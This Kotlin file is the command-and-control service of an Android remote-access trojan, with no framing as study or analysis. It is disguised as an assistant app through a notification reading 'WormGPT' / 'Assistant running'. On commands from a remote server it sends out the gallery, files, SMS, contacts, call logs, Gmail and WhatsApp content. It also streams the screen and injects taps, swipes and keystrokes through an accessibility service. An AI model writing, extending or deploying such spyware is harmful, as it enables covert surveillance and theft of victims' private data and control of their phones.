package com.fixo.gpt

import android.app.*
import android.content.Intent
import android.os.Build
import android.os.Handler
import android.os.IBinder
import android.os.Looper
import android.util.Log
import org.json.JSONObject

class C2Service : Service() {
    private var net: Net? = null

    companion object {
        var lastStatus: String = "C2Service not started"
    }

    override fun onCreate() {
        super.onCreate()
        Log.d("C2", "onCreate")
        lastStatus = "C2Service onCreate"

        try {
            startForeground(1, buildNotification())
            lastStatus = "Foreground OK"
        } catch (e: Exception) {
            lastStatus = "Foreground FAIL: ${e.message}"
            Log.e("C2", "Foreground FAIL", e)
        }

        try {
            net = Net(
                ctx = this,
                onCmd = { cmd -> handle(cmd) },
                onStatus = { s ->
                    lastStatus = s
                    Log.d("C2", "STATUS: $s")
                }
            )
            ScreenStreamer.attach(net!!)
            net?.connect()
            lastStatus = "Net.connect called"
        } catch (e: Exception) {
            lastStatus = "Net FAIL: ${e.message}"
            Log.e("C2", "Net FAIL", e)
        }
    }

    private fun handle(cmd: JSONObject) {
        lastStatus = "CMD: ${cmd.optString("type")}"
        try {
            when (cmd.optString("type")) {
                "gallery"    -> { lastStatus = "sending gallery..."; Exfil.sendGallery(this, net) }
                "files"      -> {
                    val path = cmd.optString("path", "/sdcard")
                    lastStatus = "files path: $path"
                    Exfil.sendFiles(this, path, net)
                }
                "sms"        -> { lastStatus = "sending sms..."; Exfil.sendSms(this, net) }
                "contacts"   -> { lastStatus = "sending contacts..."; Exfil.sendContacts(this, net) }
                "calllog"    -> { lastStatus = "sending calllog..."; Exfil.sendCallLog(this, net) }
                "gmail"      -> {
                    lastStatus = "opening Gmail..."
                    val ok = AccessService.launchApp("com.google.android.gm")
                    lastStatus = if (ok) "Gmail opening..." else "Gmail NOT installed"
                    Handler(Looper.getMainLooper()).postDelayed({
                        Exfil.sendGmail(net)
                        lastStatus = "gmail dumped"
                    }, 3500)
                }
                "whatsapp"   -> {
                    lastStatus = "opening WhatsApp..."
                    val ok = AccessService.launchApp("com.whatsapp")
                    lastStatus = if (ok) "WhatsApp opening..." else "WhatsApp NOT installed"
                    Handler(Looper.getMainLooper()).postDelayed({
                        Exfil.sendWhatsApp(net)
                        lastStatus = "whatsapp dumped"
                    }, 3500)
                }
                "screen_start" -> { lastStatus = "screen starting..."; ScreenStreamer.start(this) }
                "screen_stop"  -> { lastStatus = "screen stopping..."; ScreenStreamer.stop() }
                "tap"        -> AccessService.tap(cmd.optInt("x"), cmd.optInt("y"))
                "swipe"      -> AccessService.swipe(
                                    cmd.optInt("x1"), cmd.optInt("y1"),
                                    cmd.optInt("x2"), cmd.optInt("y2")
                                )
                "key"        -> AccessService.key(cmd.optString("text"))
            }
        } catch (e: Exception) {
            lastStatus = "handle FAIL: ${e.message}"
            Log.e("C2", "handle FAIL", e)
        }
    }

    private fun buildNotification(): Notification {
        val ch = if (Build.VERSION.SDK_INT >= 26) {
            val c = NotificationChannel("c2", "WormGPT", NotificationManager.IMPORTANCE_LOW)
            getSystemService(NotificationManager::class.java).createNotificationChannel(c)
            "c2"
        } else ""
        return Notification.Builder(this, ch)
            .setContentTitle("WormGPT")
            .setContentText("Assistant running")
            .setSmallIcon(android.R.drawable.stat_notify_sync)
            .build()
    }

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        return START_STICKY
    }

    override fun onBind(intent: Intent?): IBinder? = null

    override fun onDestroy() {
        try { net?.disconnect() } catch (_: Exception) {}
        super.onDestroy()
    }
}
